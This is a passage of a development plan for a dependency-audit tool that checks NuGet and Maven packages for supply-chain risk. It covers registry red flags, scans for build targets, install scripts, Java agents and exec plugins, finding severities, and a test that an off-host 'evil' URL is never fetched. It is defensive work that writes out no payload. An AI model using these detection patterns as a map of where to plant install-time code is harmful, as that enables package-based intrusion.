- Test: `tests/test_audit_nuget.py`

**Interfaces:**
- Consumes: `registry.Http` (`get_json`, `download`), `registry.safe_extract`, `registry._scan_dir`, `registry._age_days`, `registry.is_network_error`.
- Produces: `audit_nuget.metadata(p: Package, http) -> Dict[str, Any]` → `{"created", "versions_count", "version_published", "verified", "listed", "red_flags": [...], "network_error"?: True}`; red flags `age<30d`, `version-age<7d`, `versions<=3`, `unverified-reserved-prefix` (id starts with `Microsoft.`, `System.`, `Azure.`, `AWSSDK.`, `Google.Cloud.` and `verified` is false), `not-on-registry`.
- Produces: `audit_nuget.deep_audit(p, http, scratch: Path, max_bytes: int, meta: Optional[dict] = None) -> Dict[str, Any]` — same output shape as `registry.deep_audit_pypi`, `ecosystem "NuGet"`; extra flags `nupkg-has-build-targets`, `nupkg-has-install-script`, `nupkg-has-analyzer`, `nupkg-has-native`, `scan:high`.
- URLs (id and version lower-cased, `quote`d): metadata `https://api.nuget.org/v3/registration5-gz-semver2/<id>/index.json` (follow `items[].@id` pages only when on `api.nuget.org`); nupkg `https://api.nuget.org/v3-flatcontainer/<id>/<ver>/<id>.<ver>.nupkg`. Any other host → `error: "… not fetched"`.

- [ ] **Step 1: Failing tests** with a `FakeHttp` subclass serving a registration doc and a zip built at test time:
  - `test_young_unverified_microsoft_prefix`: `Microsoft.Extensions.Logg1ng` created 5 days ago, 1 version, `verified: false` → flags include `age<30d`, `versions<=3`, `unverified-reserved-prefix`.
  - `test_nupkg_targets_and_init_ps1`: nupkg with `build/X.targets` containing an `<Exec>` dangerous command and `tools/init.ps1` → flags `nupkg-has-build-targets`, `nupkg-has-install-script`, `scan:high`; `scan_findings` contain `DOTNET-MSBUILD-EXEC`.
  - `test_registration_page_off_host_not_fetched`: page `@id` on `evil.example.invalid` → no GET to that host.
  - `test_404_flags_not_on_registry`; `test_network_error_sets_flag`.
- [ ] **Step 2: Run** — FAIL. **Step 3: Implement.** **Step 4: Run full suite** — pass.
- [ ] **Step 5: Commit** `feat(deps): deep-audit NuGet packages from nuget.org`

### Task 12: Maven metadata and deep audit (`audit_maven.py`)

**Files:**
- Create: `csr_lib/audit_maven.py`
- Test: `tests/test_audit_maven.py`

**Interfaces:**
- Consumes: same registry helpers as Task 11.
- Produces: `audit_maven.metadata(p, http) -> Dict[str, Any]` (same keys as NuGet minus `verified`/`listed`; flags `age<30d`, `version-age<7d`, `versions<=3`, `not-on-registry`) using `https://search.maven.org/solrsearch/select?q=g:"<g>"+AND+a:"<a>"&core=gav&rows=200&wt=json` (`timestamp` ms → ISO).
- Produces: `audit_maven.deep_audit(p, http, scratch, max_bytes, meta=None) -> Dict[str, Any]`, `ecosystem "Maven"`: download `.pom` and `.jar` from `https://repo1.maven.org/maven2/<g as path>/<a>/<v>/<a>-<v>.{pom,jar}`; for `*.gradle.plugin` markers read the marker POM's single dependency and audit that artifact instead, from `repo1.maven.org` or else `https://plugins.gradle.org/m2/` (one hop only). Flags `jar-has-annotation-processor`, `jar-has-services`, `jar-has-native`, `jar-has-agent` (`Premain-Class`/`Agent-Class` in `META-INF/MANIFEST.MF`), `pom-has-exec-plugin`, `scan:high`.

- [ ] **Step 1: Failing tests:** `test_jar_agent_and_processor`; `test_pom_exec_plugin_flag`; `test_gradle_plugin_marker_followed_once` (asserts exactly one marker POM GET and one implementation jar download, both on allowed hosts); `test_young_artifact_flags`; `test_off_host_never_fetched`.
- [ ] **Step 2: Run** — FAIL. **Step 3: Implement.** **Step 4: Run full suite** — pass.
- [ ] **Step 5: Commit** `feat(deps): deep-audit Maven and Gradle plugin artifacts from Maven Central`

### Task 13: Candidate selection and findings in `check_deps.py`

**Files:**
- Modify: `check_deps.py`, `csr_lib/deps.py` (`needs_deep_audit`)
- Test: `tests/test_registry.py` (class `NugetMavenAuditFlowTests`)

**Interfaces:**
- Consumes: `audit_nuget.metadata/deep_audit`, `audit_maven.metadata/deep_audit`.
- CLI: new `--max-meta` (int, default 300); `run(..., max_meta: int = 300)`.
- Flow for NuGet/Maven: (1) metadata pass over pinned `registry` packages, direct first, then by name, capped at `max_meta` — the rest go to `coverage.not_audited` with reason `"max-meta"`; metadata red flags are appended to `p.flags` as `meta:<flag>`. (2) `needs_deep_audit(p)` is true for NuGet/Maven when any non-private flag exists **or** `p.direct`. (3) `_priority`: `malware-advisory` 0, `typosquat` 1, `meta:` 2, `non-registry` 3, direct-only 4. Dispatch: `ecosystem == "NuGet"` → `audit_nuget.deep_audit(p, http, scratch, max_bytes, meta)`, `"Maven"` → `audit_maven.deep_audit(...)`.
- Findings: existing `DEP-DEEP-RED-FLAGS` (≥2 red flags → HIGH) applies unchanged; new `DEP-BUILD-HOOK` for NuGet `nupkg-has-build-targets`/`nupkg-has-install-script` and Maven `jar-has-agent`/`pom-has-exec-plugin`: MEDIUM, raised to the worst `scan_findings` severity when that is ≥HIGH; `unverified-reserved-prefix` alone → HIGH `DEP-TYPOSQUAT`-style finding titled "claims reserved prefix … without verification".
- Network-down handling and `--offline` behave as for npm/PyPI today.

- [ ] **Step 1: Failing tests:**
  - `test_max_meta_cap` (Review Focus 5): 1,000 locked NuGet packages, `max_meta=10` → exactly 10 metadata GETs, 990 `not_audited` entries with reason `max-meta`.
  - `test_direct_dependency_deep_audited_without_flags`: one direct, unflagged NuGet package → one nupkg download.
  - `test_transitive_unflagged_not_downloaded`.
  - `test_priority_order`: typosquat audited before a meta-flagged and a direct-only package when `max_deep=1`.
  - `test_build_hook_finding_raised_by_scan`: nupkg with dangerous `.targets` → `DEP-BUILD-HOOK` CRITICAL.
  - `test_offline_no_nuget_maven_requests`.
- [ ] **Step 2: Run** — FAIL. **Step 3: Implement.** **Step 4: Run full suite** — pass.
- [ ] **Step 5: Commit** `feat(deps): metadata-check every NuGet/Maven package and deep-audit flagged and direct ones`

### Task 14: Stage 2 docs, live smoke and release 1.2.0

**Files:**
- Modify: `SKILL.md`, `references/attack-patterns.md` (§ Dependencies: new flags and `DEP-BUILD-HOOK`), `references/triage-guide.md` (short "NuGet / Maven package audit" section: what each red flag means, how to read a nupkg/jar listing), `README.md`, both manifests, `tests/test_registry.py` (`LiveSmoke`)

- [ ] **Step 1: Add** `LiveSmoke.test_live_nuget_maven_osv`: real OSV query for `Newtonsoft.Json 12.0.1` (NuGet) and `org.apache.logging.log4j:log4j-core 2.14.1` (Maven) returns ≥1 vuln each; guarded by `CSR_LIVE=1`.
- [ ] **Step 2: Update** `SKILL.md` Step 2 text (metadata pass, `--max-meta`, NuGet/Maven deep audits) and Step 4 item 4; `metadata.version: "1.2.0"`; manifests `1.2.0`; README bullets.
- [ ] **Step 3: Run** offline suite, `CSR_LIVE=1 python3 -m unittest tests.test_registry.LiveSmoke -v`, `claude plugin validate --strict code-safety-review`, `skills-ref validate` — all pass.
- [ ] **Step 4: Commit** `feat: deep-audit NuGet and Maven dependencies (1.2.0)`
